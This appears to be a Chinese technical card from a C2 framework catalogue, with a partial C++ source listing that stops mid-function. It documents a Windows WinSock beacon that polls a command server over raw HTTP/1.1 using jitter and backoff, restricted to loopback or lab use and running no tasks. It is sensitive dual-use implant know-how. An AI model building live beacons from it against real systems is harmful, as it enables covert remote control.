# 基于 WinSock 的原始 HTTP/1.1 beacon（R-C2X-52）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x 工具集）`cl`、Windows SDK 10.0.22621（`winsock2.h`、`ws2tcpip.h`、`ws2_32.lib`）、系统自带 `ws2_32.dll`（Winsock 2.2） ｜ 前提与权限：仅连接本地或已授权隔离靶场自建明文 HTTP 服务；本机可出站访问 `<C2_HOST>:<C2_PORT>`；普通用户权限，不写注册表、不装服务、不改系统代理、不执行任务 ｜ 动作：WSAStartup → getaddrinfo → socket(AF_INET,SOCK_STREAM,IPPROTO_TCP) → 非阻塞 connect + select 等待 `<CONNECT_TIMEOUT_MS>` → send GET `<URI_GET>` → recv 循环解析状态行与头 → Content-Length 定长读满或 Transfer-Encoding: chunked 逐块读或 204/304 无体 → POST `<URI_POST>` + Content-Length 回传结果 → closesocket 后按 1s/2s/4s 指数退避重连 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI_GET>`、`<URI_POST>`、`<USER_AGENT>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<CONNECT_TIMEOUT_MS>`、`<MAX_BACKOFF_MS>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应清单行 R-C2X-52，给出用 WinSock 直接拼装 HTTP/1.1 报文的最小 beacon 骨架，重点是原始报文成帧：`Content-Length` 定长读满、`Transfer-Encoding: chunked` 逐块解码、`204`/`304` 无体判定、非阻塞连接超时、收发超时与指数退避。源码为单文件 C++17，不依赖自定义头文件，不提交编译产物。

只连接本机回环或已授权隔离靶场里自建的明文 HTTP 服务。源码默认只指向 `127.0.0.1`，不含真实 C2 地址、域名、令牌、凭据或密钥。`--selftest` 只把拼装好的 GET/POST 请求文本打印到 stdout，不调用 `WSAStartup`，不创建套接字，不发起任何连接。程序没有命令执行逻辑：收到 `200` 响应体后只记录长度，并用固定探测 JSON 通过 POST 回传，不发真实任务、不解析或执行任务内容。与 [HTTP 轮询（WinHTTP）](../beacon/HTTP轮询WinHTTP.md)（R-C2X-01）的差别是 R-C2X-01 走 WinHTTP 与 TLS、按 D04 发信封，本卡走原始 TCP 与明文 HTTP/1.1，用于验证 HTTP 报文边界与连接生命周期。

## 调用链关键约定与易错点

### 1. Raw HTTP 与 WinHTTP 的差异

WinHTTP 在 `WinHttpOpen`/`WinHttpSendRequest`/`WinHttpReceiveResponse` 内部处理请求行、头、重定向、响应去分块与连接复用；WinSock 只提供字节流，本卡必须自己拼装与解析：无自动重定向（`301`/`302`/`307`/`308` 只读 `Location` 不跟随）；无自动缓存与 Cookie（`Cache-Control`、`Set-Cookie`/`Cookie` 状态不维护，每轮请求头完全一致）；无自动去分块（`chunked` 按 RFC 9112 §7.1 自行解码，`Content-Length` 自行读满，不能把一次 `recv` 当作一条完整响应）；无 TLS（明文 HTTP/1.1，不做证书校验、SNI 与 ALPN，不能用于 D04 的 HTTPS 端点）。固定头顺序为 `Host`、`User-Agent`、`Accept: */*`、`Connection: keep-alive`，POST 追加 `Content-Type` 与 `Content-Length`；没有 `Accept-Encoding`、`Accept-Language`、`Referer` 等浏览器头。

### 2. 非阻塞 connect + select 与 SO_ERROR 判读

`connect` 前先 `ioctlsocket(fd, FIONBIO, &one)`；立即返回 `SOCKET_ERROR` 且 `WSAGetLastError()` 为 `WSAEWOULDBLOCK`/`WSAEINPROGRESS` 属正常，其他错误码为立即失败。随后 `select(0, nullptr, &wfds, nullptr, &tv)` 等待可写，超时值为 `<CONNECT_TIMEOUT_MS>`（Windows 下 `select` 第一参数忽略，传 0）。易错点：`select` 可写只表示连接尝试已结束，**不代表成功**，连接被拒或不可达时同样可写，必须用 `getsockopt(fd, SOL_SOCKET, SO_ERROR, ...)` 判读，`so_err == 0` 才算连上。确认后再把套接口切回阻塞（`FIONBIO` 置 0）并设 `SO_RCVTIMEO`/`SO_SNDTIMEO`；Windows 上这两个选项只对阻塞套接口生效，非阻塞模式下 `recv`/`send` 立刻返回 `WSAEWOULDBLOCK`，超时设置形同虚设。本卡把 `<CONNECT_TIMEOUT_MS>` 同时用作连接等待与收发超时毫秒值，避免引入卡外占位符。

### 3. send 短写与 recv 循环、TCP 粘包

`send` 允许只发出部分字节，必须循环推进偏移量直到全部发出；返回 0 或 `SOCKET_ERROR` 按 `WSAETIMEDOUT` → `E_TIMEOUT`、其余 → `E_NET` 处理并关闭套接口。`recv` 返回边界与 HTTP 消息边界无关：一次可能返回半行状态行，也可能含后续响应字节。本卡用 `HttpReader` 维护每连接缓冲，`read_crlf_line` 只在缓冲中找 `\r\n`，`read_exact` 按字节数补齐。状态行、头行、trailer 行只认 CRLF 结束，裸 CR/LF 按 `E_FRAME` 拒绝。`recv` 返回 0 表示对端关闭，`SOCKET_ERROR` 表示超时或链路错误，两者都走 `closesocket` 与退避。

### 4. Content-Length 与 Transfer-Encoding: chunked 的报文边界

按 RFC 9112 §6.1–6.3、§7.1 与 D03 §4.1：同时出现 `Transfer-Encoding` 与 `Content-Length` 视为可疑报文，按 `E_FRAME` 立即断开（防请求/响应走私）；`Transfer-Encoding` 只接受 `chunked`，`Content-Length` 只接受十进制数字，重复头值不一致按 `E_FRAME` 拒绝。`chunked` 逐块读取：先读以 CRLF 结尾的十六进制块长行（可带 `;` 块扩展，本卡忽略扩展），块长为 0 时读 trailer 行直到空行 CRLF 结束；非 0 块长按 `read_exact` 读满数据字节，再读一行必须恰为空行（CRLF），否则按 `E_FRAME`。块长与累计体长受单响应上限 `kMaxResponseBytes = 1048576`（与 D02 `<MAX_FRAME>` 默认值一致）约束，超限直接断开防内存放大。HTTP 分块只负责还原 HTTP 体，不等于 D03 信封的分片 `seq`/`total`，不得把 chunk 边界当作任务分片边界。

### 5. 204/304、状态码判读与超时

`204 No Content` 与 `304 Not Modified` 按 RFC 9110 §6.4.1、§15.3.5 视为无体，响应头空行后直接结束本轮，不调用 `recv` 等体。`200 OK` 读满体后回传 POST 探测体。状态码按 D02 第 5.2 节分类：`401` → `E_AUTH`（rc=4）、`403` → `E_PERM`（rc=4）、`404` → `E_NOT_FOUND`（rc=1）、`429` → `E_RATE_LIMIT`（rc=2）、`413` → `E_FRAME`（rc=3）、`5xx` → `E_INTERNAL`（rc=2）。本卡只有 `401`/`403` 触发致命退出 4，其余单轮状态码、解析失败、TCP 错误均只丢弃本轮，不退出主循环。

### 6. 退避、jitter 与 D03/D04 对齐或差异

成功一轮后按 `<BEACON_INTERVAL> ×（1 ± <JITTER>/100）` 取均匀随机毫秒数休眠；失败一轮后按 `1s、2s、4s、8s…` 指数退避重连，上限 `<MAX_BACKOFF_MS>`，退避不加 jitter 以保持 1s/2s/4s 可观测节奏；休眠与退避按 ≤200ms 分片检查停止标志，Ctrl+C 在 200ms 内退出 0；成功一轮清零连续失败计数。

与 D03（[协议与帧格式约定](../协议与帧格式约定.md)）和 D04（[server/API契约.md](../server/API契约.md)）的对齐：HTTP/1.1 体边界按 `Content-Length`/`chunked`、204 无体、`rc` 0–4 与 `E_*` 短码、`<MAX_FRAME>` 体上限、`<BEACON_INTERVAL>`/`<JITTER>` 取值范围均与 D02/D03/D04 一致。保留的差异（D03 §8.3 要求写明，不自行新增字段）：清单行写 `GET <URI_GET>`，D04 第 4 节把 `/poll`、`/result` 都定义为 `POST` 并要求 `Authorization: Bearer <AUTH_TOKEN>` 与 `beacon`/`result` 信封；本卡按清单行发 `GET <URI_GET>`、POST `<URI_POST>`，使用固定头顺序且不带鉴权头、不做 `/register`、不生成 D03 信封，POST 体为固定探测 JSON `{"probe":"raw-http11-beacon","round":N}`。因此**本卡不能直接对接按 D04 实现的 HTTPS 服务端**，只用于自建本地明文 HTTP 服务的报文成帧自检；对接 D04 应改用 [HTTP 轮询（WinHTTP）](../beacon/HTTP轮询WinHTTP.md)。`Host` 头附带 `:端口` 是 RFC 9112 §3.2 对非默认端口的要求，与清单行 `Host: <C2_HOST>` 简写不同；`getaddrinfo` 限制 `AF_INET` 只解析 IPv4，与 D02 `<C2_HOST>` 允许 IPv6 不同。5 个行内占位符（`<URI_GET>`、`<URI_POST>`、`<USER_AGENT>`、`<CONNECT_TIMEOUT_MS>`、`<MAX_BACKOFF_MS>`）来自清单行，D02 第 2.2 节尚未登记，写卡时回填。

## 配置占位符与日志表

### 占位符与配置注入优先级

按 D02 第 2、3 节，合并顺序为 `命令行 > CSKF_<NAME> 环境变量 > JSON 配置文件字段 > 编译期默认宏`；配置文件路径按 `--config` > `CSKF_CONFIG` > `./cskf.json` 解析，显式指定但不存在退出 1（`E_ARG`），默认路径不存在跳过文件层。配置文件只读取本卡字段，未知字段忽略；带 BOM、非 UTF-8、超过 1 MiB、JSON 畸形、重复键或顶层非对象退出 3（`E_VERIFY`）。本卡不使用 `<AUTH_TOKEN>`，不读写任何鉴权凭据。

| 占位符 | 类型与默认值（D02 或本卡） | 命令行参数 | 环境变量 | JSON 字段 | 编译期宏 | 取值约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1` | `--c2-host` | `CSKF_C2_HOST` | `c2_host` | `CSKF_C2_HOST_DEFAULT` | 1–253 字符，`[A-Za-z0-9.-]`，无协议/端口/路径 |
| `<C2_PORT>` | uint16，默认 `8443` | `--c2-port` | `CSKF_C2_PORT` | `c2_port` | `CSKF_C2_PORT_DEFAULT` | 1–65535；明文靶场服务常改为 `8080` |
| `<URI_GET>` | string，默认 `/api/v1/poll` | `--uri-get` | `CSKF_URI_GET` | `uri_get` | `CSKF_URI_GET_DEFAULT` | 以 `/` 开头，1–256 字符，`[A-Za-z0-9._~/-]`，无 `//`、`?`、`#`、空格 |
| `<URI_POST>` | string，默认 `/api/v1/result` | `--uri-post` | `CSKF_URI_POST` | `uri_post` | `CSKF_URI_POST_DEFAULT` | 同 `<URI_GET>` |
| `<USER_AGENT>` | string，默认 `CSKF-Lab-RawHTTP11/1.0` | `--user-agent` | `CSKF_USER_AGENT` | `user_agent` | `CSKF_USER_AGENT_DEFAULT` | 1–128 字符可打印 ASCII，禁止 CR/LF（防头注入） |
| `<BEACON_INTERVAL>` | uint32 秒，默认 `60` | `--beacon-interval` | `CSKF_BEACON_INTERVAL` | `beacon_interval` | `CSKF_BEACON_INTERVAL_DEFAULT` | 1–86400；实际间隔 = 间隔 ×（1 ± 抖动/100） |
| `<JITTER>` | int 百分比，默认 `20` | `--jitter` | `CSKF_JITTER` | `jitter` | `CSKF_JITTER_DEFAULT` | 0–90；0 为固定周期 |
| `<CONNECT_TIMEOUT_MS>` | uint32 毫秒，默认 `3000` | `--connect-timeout-ms` | `CSKF_CONNECT_TIMEOUT_MS` | `connect_timeout_ms` | `CSKF_CONNECT_TIMEOUT_MS_DEFAULT` | 100–60000；同时用于 `select` 与 `SO_RCVTIMEO`/`SO_SNDTIMEO` |
| `<MAX_BACKOFF_MS>` | uint32 毫秒，默认 `30000` | `--max-backoff-ms` | `CSKF_MAX_BACKOFF_MS` | `max_backoff_ms` | `CSKF_MAX_BACKOFF_MS_DEFAULT` | 1000–300000；1s/2s/4s 退避上限 |

程序另有自检参数，不属于 D02 占位符：`--config <path>`、`--selftest`（只打印拼装请求文本）、`--max-polls <N>`（完成 N 轮后退出 0，0 或不写表示持续轮询）、`--help`。配置文件示例（回环靶场值，不含真实地址与凭据）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8080,
  "uri_get": "/api/v1/poll",
  "uri_post": "/api/v1/result",
  "user_agent": "CSKF-Lab-RawHTTP11/1.0",
  "beacon_interval": 60,
  "jitter": 20,
  "connect_timeout_ms": 3000,
  "max_backoff_ms": 30000
}
```
条件：仅用于已授权隔离靶场或本机回环自建明文 HTTP 服务；`c2_port` 需与自建服务监听端口一致，含真实地址或凭据的配置文件不得入库。
检测/噪声：配置文件本身不是网络检测对象；Sysmon 11（FileCreate）只在创建或写入该文件时记录，日志与配置不要放进版本库。

### 退出码与错误短码（D02 第 5 节）

| 退出码 | 覆盖短码 | 本卡触发条件 |
| --- | --- | --- |
| 0 | `E_OK` | `--selftest` 打印完成、`--max-polls` 完成、Ctrl+C/Ctrl+Break 正常停止 |
| 1 | `E_ARG`、`E_NOT_FOUND` | 未知参数或缺值、显式 `--config` 不存在、必填项缺失或格式/范围非法；服务端 `404` 对应 `E_NOT_FOUND` 但只记日志丢弃本轮 |
| 2 | `E_NET`、`E_TIMEOUT`、`E_RATE_LIMIT`、`E_INTERNAL` | `WSAStartup`/`getaddrinfo`/`socket` 失败、连接超时或重置、收发超时、服务端 `429`/`5xx`；网络与超时类触发退避，HTTP 状态类只丢弃本轮 |
| 3 | `E_VERIFY`、`E_FRAME`、`E_JSON`、`E_VERSION`、`E_TYPE` | 配置文件 BOM/非 UTF-8/畸形/重复键/字段类型不符，或响应状态行与头解析失败、chunked 块长非法、CL 与 TE 并存、响应体超上限；单轮解析失败只丢弃本轮 |
| 4 | `E_PERM`、`E_AUTH` | 服务端返回 `401`/`403`，视作鉴权或权限失败，立即停止并退出 |

### 日志字段（stderr JSON Lines）

按 D02 第 4 节：每行一个完整 UTF-8 无 BOM JSON 对象，行尾 `\n`，单条 ≤4 KiB；固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`（`DEBUG`/`INFO`/`WARN`/`ERROR`）、`component`（固定 `rawhttp11`）、`event`、`session_id`（恒为 `""`）、`task_id`（恒为 `""`）、`rc`（0–4）、`msg`（单行，≤256 字符）；可选字段 `err`（短码加原因）、`remote_addr`（`IP:端口`）、`bytes`（本次读写字节数）、`duration_ms`。不打印头原文、令牌与载荷。示例（IP、时间为虚构值）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"rawhttp11","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config merged"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"rawhttp11","event":"connect.ok","session_id":"","task_id":"","rc":0,"msg":"connected","remote_addr":"127.0.0.1:8080","bytes":0,"duration_ms":3}
{"ts":"2026-12-22T08:00:00.144Z","level":"INFO","component":"rawhttp11","event":"beacon.sent","session_id":"","task_id":"","rc":0,"msg":"GET request sent","remote_addr":"127.0.0.1:8080","bytes":104,"duration_ms":4}
{"ts":"2026-12-22T08:00:00.150Z","level":"INFO","component":"rawhttp11","event":"http.status","session_id":"","task_id":"","rc":0,"msg":"HTTP 204 no body","remote_addr":"127.0.0.1:8080","bytes":0,"duration_ms":6}
{"ts":"2026-12-22T08:00:06.181Z","level":"ERROR","component":"rawhttp11","event":"connect.failed","session_id":"","task_id":"","rc":2,"msg":"connect failed","err":"E_TIMEOUT: connect select timeout","remote_addr":"127.0.0.1:8080","bytes":0,"duration_ms":3001}
```
条件：日志只写 `stderr`，分析时重定向到仅当前用户可读写的受控文件，用完删除；可用 `jq -c .` 逐行校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；按 `event` 与 `rc` 过滤排查，`err` 只含短码与简短原因。

## 代码单元：完整可编译源码

下面按职责分为 6 段连续代码块，按序拼合（去掉各块首行段标注注释）即得完整自包含的单文件 C++17 源码，保存为 `原始HTTP11_beacon.cpp`（UTF-8 无 BOM），可直接由 MSVC x64 编译，不依赖任何自定义头文件或第三方库；注释逐段说明协议格式、套接字选项、输入来源与错误分支。

```cpp
// 原始HTTP11_beacon.cpp 第 1/6 段：文件头、编译期默认宏、错误类型与日志辅助
// 原始HTTP11_beacon.cpp — R-C2X-52 基于 WinSock 的原始 HTTP/1.1 beacon（C++17 / MSVC x64）
// 输入：命令行 > CSKF_* 环境变量 > JSON 配置文件 > 编译期默认宏（D02 第 3 节）
// 输出：GET <URI_GET> 拼装请求、可选 POST <URI_POST> 探测体回传、stderr JSON Lines 日志
// 调用链：WSAStartup(2,2) -> getaddrinfo(AF_INET) -> socket(AF_INET,SOCK_STREAM,IPPROTO_TCP)
//   -> FIONBIO=1 -> connect + select(<CONNECT_TIMEOUT_MS>) + SO_ERROR -> FIONBIO=0
//   -> SO_RCVTIMEO/SO_SNDTIMEO -> send_all(GET) -> recv 循环解析状态行与头
//   -> Content-Length / chunked / 204,304 无体 -> send_all(POST + Content-Length)
//   -> closesocket -> 成功按 interval±jitter 休眠，失败按 1s/2s/4s 退避至 <MAX_BACKOFF_MS>
// 安全边界：只连本地或授权隔离靶场自建明文 HTTP 服务；无真实地址/凭据，不执行真实任务。
// --selftest 只打印拼装的请求文本，不调用 WSAStartup、不创建套接字、不发起连接。
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>   // 必须在 windows.h 之前，避免旧版 winsock.h 类型冲突
#include <ws2tcpip.h>   // getaddrinfo、freeaddrinfo、getnameinfo、gai_strerrorA
#include <windows.h>    // Sleep、GetSystemTimeAsFileTime、控制台信号
#include <time.h>       // _gmtime64_s
#include <algorithm>
#include <atomic>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <map>
#include <random>
#include <string>
#include <vector>
#pragma comment(lib, "ws2_32.lib")

// 一、编译期默认宏（最低优先级），全部指向隔离靶场回环，不含真实资产。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443   // 沿用 D02 <C2_PORT> 默认；明文靶场用 --c2-port 8080 覆盖
#endif
#ifndef CSKF_URI_GET_DEFAULT
#define CSKF_URI_GET_DEFAULT "/api/v1/poll"
#endif
#ifndef CSKF_URI_POST_DEFAULT
#define CSKF_URI_POST_DEFAULT "/api/v1/result"
#endif
#ifndef CSKF_USER_AGENT_DEFAULT
#define CSKF_USER_AGENT_DEFAULT "CSKF-Lab-RawHTTP11/1.0"
#endif
#ifndef CSKF_BEACON_INTERVAL_DEFAULT
#define CSKF_BEACON_INTERVAL_DEFAULT 60
#endif
#ifndef CSKF_JITTER_DEFAULT
#define CSKF_JITTER_DEFAULT 20
#endif
#ifndef CSKF_CONNECT_TIMEOUT_MS_DEFAULT
#define CSKF_CONNECT_TIMEOUT_MS_DEFAULT 3000
#endif
#ifndef CSKF_MAX_BACKOFF_MS_DEFAULT
#define CSKF_MAX_BACKOFF_MS_DEFAULT 30000
#endif

namespace {
// 与 D02 <MAX_FRAME> 默认值一致，作单条 HTTP 响应体上限防内存放大；不作为独立占位符暴露。
constexpr size_t kMaxResponseBytes = 1048576;
constexpr size_t kRecvChunkBytes = 4096, kMaxLineBytes = 8192, kMaxConfigBytes = 1048576;
constexpr DWORD kSleepSliceMs = 200;  // 休眠切片上限，保证 Ctrl+C 在 200ms 内退出

// 二、统一失败描述与错误码映射（D02 第 5 节，rc 只取 0–4）
// rc 只取 0–4：0 成功、1 参数、2 网络/超时、3 校验/解析、4 权限/鉴权；detail 不含令牌与载荷。
struct Failure { int rc = 0; const char* code = "E_OK"; std::string detail; };
Failure ok() { return Failure{}; }
bool is_ok(const Failure& f) { return f.rc == 0; }
Failure make_fail(int rc, const char* code, std::string detail) {
  Failure f; f.rc = rc; f.code = code; f.detail = std::move(detail); return f;
}
// Winsock 错误归 D02 网络类退出码 2：WSAETIMEDOUT/WSAEWOULDBLOCK 归 E_TIMEOUT，其余归 E_NET。
Failure from_wsa(int wsa_err, const char* where) {
  if (wsa_err == WSAETIMEDOUT || wsa_err == WSAEWOULDBLOCK)
    return make_fail(2, "E_TIMEOUT", std::string(where) + ": WSAETIMEDOUT/WSAEWOULDBLOCK");
  char num[32]; std::snprintf(num, sizeof(num), "%d", wsa_err);
  return make_fail(2, "E_NET", std::string(where) + ": WSA error " + num);
}

// 三、UTC 时间、JSON 转义与 JSON Lines 日志（D02 第 4 节，写 stderr）
// FILETIME 是 100ns 自 1601-01-01；减去到 1970-01-01 的毫秒偏移得到 Unix 毫秒。
uint64_t now_ms() {
  FILETIME ft; GetSystemTimeAsFileTime(&ft);
  return ((static_cast<uint64_t>(ft.dwHighDateTime) << 32) | ft.dwLowDateTime) / 10000ULL - 11644473600000ULL;
}
std::string utc_now_iso8601() {
  uint64_t unix_ms = now_ms();
  time_t sec = static_cast<time_t>(unix_ms / 1000ULL);
  struct tm utc_tm {};
  if (_gmtime64_s(&utc_tm, &sec) != 0) return "1970-01-01T00:00:00.000Z";
  char date_part[32], out[40];
  std::strftime(date_part, sizeof(date_part), "%Y-%m-%dT%H:%M:%S", &utc_tm);
  std::snprintf(out, sizeof(out), "%s.%03uZ", date_part, static_cast<unsigned>(unix_ms % 1000ULL));
  return out;
}
std::string json_escape(const std::string& in) {
  std::string out; out.reserve(in.size() + 8);
  for (unsigned char c : in) {
    const char* esc = (c == '"') ? "\\\"" : (c == '\\') ? "\\\\" : (c == '\b') ? "\\b" :
                      (c == '\f') ? "\\f" : (c == '\n') ? "\\n" : (c == '\r') ? "\\r" :
                      (c == '\t') ? "\\t" : nullptr;
    if (esc != nullptr) out += esc;
    else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    else out += static_cast<char>(c);
  }
  return out;
}
std::atomic<bool> g_stop{false};
// 控制台停止信号只置标志，不在处理器里做 I/O。
BOOL WINAPI console_ctrl_handler(DWORD type) {
  if (type == CTRL_C_EVENT || type == CTRL_BREAK_EVENT) { g_stop.store(true); return TRUE; }
  return FALSE;
}
void log_line(const char* level, const char* event, int rc, const std::string& msg,
              const Failure* fail = nullptr, const std::string& remote = "",
              long long bytes = -1, long long duration_ms = -1) {
  std::string line = "{\"ts\":\"" + utc_now_iso8601() + "\",\"level\":\"" + json_escape(level) +
      "\",\"component\":\"rawhttp11\",\"event\":\"" + json_escape(event) +
      "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
      ",\"msg\":\"" + json_escape(msg.substr(0, 256)) + "\"";
  if (fail != nullptr && fail->rc != 0)
    line += ",\"err\":\"" + json_escape(std::string(fail->code) + ": " + fail->detail) + "\"";
  if (!remote.empty()) line += ",\"remote_addr\":\"" + json_escape(remote) + "\"";
  if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
  if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);
  line += "}";
  std::fprintf(stderr, "%s\n", line.c_str()); std::fflush(stderr);
}
```
```cpp
// 原始HTTP11_beacon.cpp 第 2/6 段：最小严格 JSON 对象解析器
// 四、最小严格 JSON 对象解析器：读取 cskf.json，拒绝 BOM、非法 UTF-8、重复键、顶层非对象。
int hex_digit(char c) {  // 供 \uXXXX 与 chunked 块长共用
  if (c >= '0' && c <= '9') return c - '0';
  if (c >= 'a' && c <= 'f') return 10 + (c - 'a');
  if (c >= 'A' && c <= 'F') return 10 + (c - 'A');
  return -1;
}
bool valid_utf8(const std::string& s) {
  for (size_t i = 0; i < s.size(); ) {
    unsigned char c = static_cast<unsigned char>(s[i]);
    if (c < 0x80) { ++i; continue; }
    size_t n = (c >= 0xC2 && c <= 0xDF) ? 2 : (c >= 0xE0 && c <= 0xEF) ? 3 :
               (c >= 0xF0 && c <= 0xF4) ? 4 : 0;
    if (n == 0 || i + n > s.size()) return false;
    for (size_t k = 1; k < n; ++k)
      if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
    unsigned char c1 = static_cast<unsigned char>(s[i + 1]);
    // 拒绝过长编码、UTF-16 代理区与超过 U+10FFFF。
    if ((c == 0xE0 && c1 < 0xA0) || (c == 0xED && c1 >= 0xA0) ||
        (c == 0xF0 && c1 < 0x90) || (c == 0xF4 && c1 >= 0x90)) return false;
    i += n;
  }
  return true;
}
struct JVal { bool is_string = false; std::string text; };  // 数字/布尔/null 存原始文本
class JsonObjParser {  // 最小严格 JSON 对象解析器：拒 BOM、非法 UTF-8、重复键、顶层非对象
 public:
  explicit JsonObjParser(const std::string& input) : s_(input) {}
  bool parse(std::map<std::string, JVal>& out, std::string& err) {
    if (s_.size() >= 3 && static_cast<unsigned char>(s_[0]) == 0xEF &&
        static_cast<unsigned char>(s_[1]) == 0xBB && static_cast<unsigned char>(s_[2]) == 0xBF) {
      err = "UTF-8 BOM not allowed"; return false;
    }
    if (!valid_utf8(s_)) { err = "invalid UTF-8"; return false; }
    ws(); if (!eat('{')) { err = "top-level must be object"; return false; }
    ws(); if (eat('}')) return true;
    for (;;) {
      ws(); std::string key;
      if (!str(key)) { err = "invalid object key"; return false; }
      ws(); if (!eat(':')) { err = "expected ':'"; return false; } ws();
      if (out.count(key)) { err = "duplicate key"; return false; }
      JVal v; if (!val(v)) { err = "invalid value"; return false; }
      out[key] = v; ws();
      if (eat('}')) return true;
      if (!eat(',')) { err = "expected ',' or '}'"; return false; }
    }
  }
 private:
  const std::string& s_; size_t p_ = 0;
  void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\n' || s_[p_] == '\r')) ++p_; }
  bool eat(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }
  bool str(std::string& out) {  // RFC 8259 字符串；配置文件为直接 UTF-8，不接受 \u 转义
    if (!eat('"')) return false;
    out.clear();
    while (p_ < s_.size()) {
      unsigned char c = static_cast<unsigned char>(s_[p_++]);
      if (c == '"') return true;
      if (c < 0x20) return false;  // 控制字符必须转义
      if (c != '\\') { out += static_cast<char>(c); continue; }
      if (p_ >= s_.size()) return false;
      char e = s_[p_++];
      const char* lit = (e == '"') ? "\"" : (e == '\\') ? "\\" : (e == '/') ? "/" : (e == 'b') ? "\b" :
                        (e == 'f') ? "\f" : (e == 'n') ? "\n" : (e == 'r') ? "\r" : (e == 't') ? "\t" : nullptr;
      if (lit == nullptr) return false;
      out += lit;
    }
    return false;
  }
  bool val(JVal& f) {  // 字符串/数字/true/false/null；嵌套未知字段仅做括号配对跳过
    if (p_ >= s_.size()) return false;
    char c = s_[p_]; f.is_string = (c == '"');
    if (f.is_string) return str(f.text);
    if (c == '{' || c == '[') {
      int bal = 1; char close = (c == '{') ? '}' : ']'; ++p_; std::string t;
      while (p_ < s_.size() && bal > 0) {
        if (s_[p_] == '"') { if (!str(t)) return false; continue; }
        if (s_[p_] == c) ++bal; else if (s_[p_] == close) --bal;
        ++p_;
      }
      return bal == 0;
    }
    size_t st = p_;
    if (c == '-') ++p_;
    while (p_ < s_.size() && ((s_[p_] >= '0' && s_[p_] <= '9') || s_[p_] == '.' ||
           s_[p_] == 'e' || s_[p_] == 'E' || s_[p_] == '+' || s_[p_] == '-')) ++p_;
    f.text = s_.substr(st, p_ - st);
    if (!f.text.empty()) return true;
    for (const char* lit : {"true", "false", "null"}) {
      size_t n = std::strlen(lit);
      if (s_.compare(p_, n, lit) == 0) { p_ += n; f.text = lit; return true; }
    }
    return false;
  }
};
```
```cpp
// 原始HTTP11_beacon.cpp 第 3/6 段：配置结构、命令行、四层合并与 HTTP 请求拼装
// 五、配置结构、命令行与四层合并（D02 第 3.2 节）
struct Config {
  std::string config_path = CSKF_CONFIG_DEFAULT;
  bool config_explicit = false;
  std::string host, uri_get, uri_post, user_agent;
  uint16_t port = 0;
  uint32_t beacon_interval = 0, connect_timeout_ms = 0, max_backoff_ms = 0, max_polls = 0;
  int jitter = 0;
  bool selftest = false;
};
using CliOverrides = std::map<std::string, std::string>;  // 键为 D02 JSON 字段名
enum class CliResult { Ok, Help, Error };

void print_usage() {
  std::printf("R-C2X-52 raw HTTP/1.1 beacon (local/lab HTTP only)\n"
      "  --config <path> --c2-host <h> --c2-port <p> --uri-get <uri> --uri-post <uri>\n"
      "  --user-agent <ua> --beacon-interval <s> --jitter <pct>\n  --connect-timeout-ms <ms> --max-backoff-ms <ms> --max-polls <n> --selftest --help\n");
}
CliResult parse_cli(int argc, char** argv, Config& cfg, CliOverrides& cli, std::string& err) {
  // 除 --config 与 --selftest 外，去掉 "--" 并把 '-' 换 '_' 就是 D02 JSON 字段名。
  for (int i = 1; i < argc; ++i) {
    std::string arg = argv[i];
    if (arg == "--help") return CliResult::Help;
    if (arg == "--selftest") { cfg.selftest = true; continue; }
    if (arg != "--config" && arg.rfind("--", 0) != 0) { err = "unknown argument: " + arg; return CliResult::Error; }
    if (i + 1 >= argc) { err = "missing value for " + arg; return CliResult::Error; }
    std::string val = argv[++i];
    if (arg == "--config") { cfg.config_path = val; cfg.config_explicit = true; continue; }
    std::string key = arg.substr(2); for (char& ch : key) if (ch == '-') ch = '_'; cli[key] = val;
  }
  return CliResult::Ok;
}
bool parse_u32_strict(const std::string& s, uint32_t& out) {
  if (s.empty() || s.size() > 10) return false;  // 拒绝正负号、空白、十六进制
  uint64_t v = 0;
  for (char c : s) {
    if (c < '0' || c > '9') return false;
    v = v * 10 + static_cast<uint64_t>(c - '0');
    if (v > 0xFFFFFFFFULL) return false;
  }
  out = static_cast<uint32_t>(v); return true;
}
// 按 命令行 > CSKF_<NAME> > JSON 字段 > 编译宏 取最终值；返回 1=命中、0=用默认、-1=JSON 类型不符。
int lookup_layer(const CliOverrides& cli, const std::string& key,
                 const std::map<std::string, JVal>& json, bool need_string,
                 std::string& out, const char* macro_default) {
  auto cit = cli.find(key);
  if (cit != cli.end()) { out = cit->second; return 1; }
  std::string env_name = "CSKF_";
  for (char c : key) env_name += static_cast<char>(std::toupper(static_cast<unsigned char>(c)));
  const char* env = std::getenv(env_name.c_str());
  if (env != nullptr && *env != '\0') { out = env; return 1; }
  auto jit = json.find(key);
  if (jit != json.end()) {
    if (jit->second.is_string != need_string) return -1;
    out = jit->second.text; return 1;
  }
  out = macro_default; return 0;
}
std::string resolve_text(const CliOverrides& cli, const std::string& key,
                         const std::map<std::string, JVal>& json, const char* macro_default, bool& bad) {
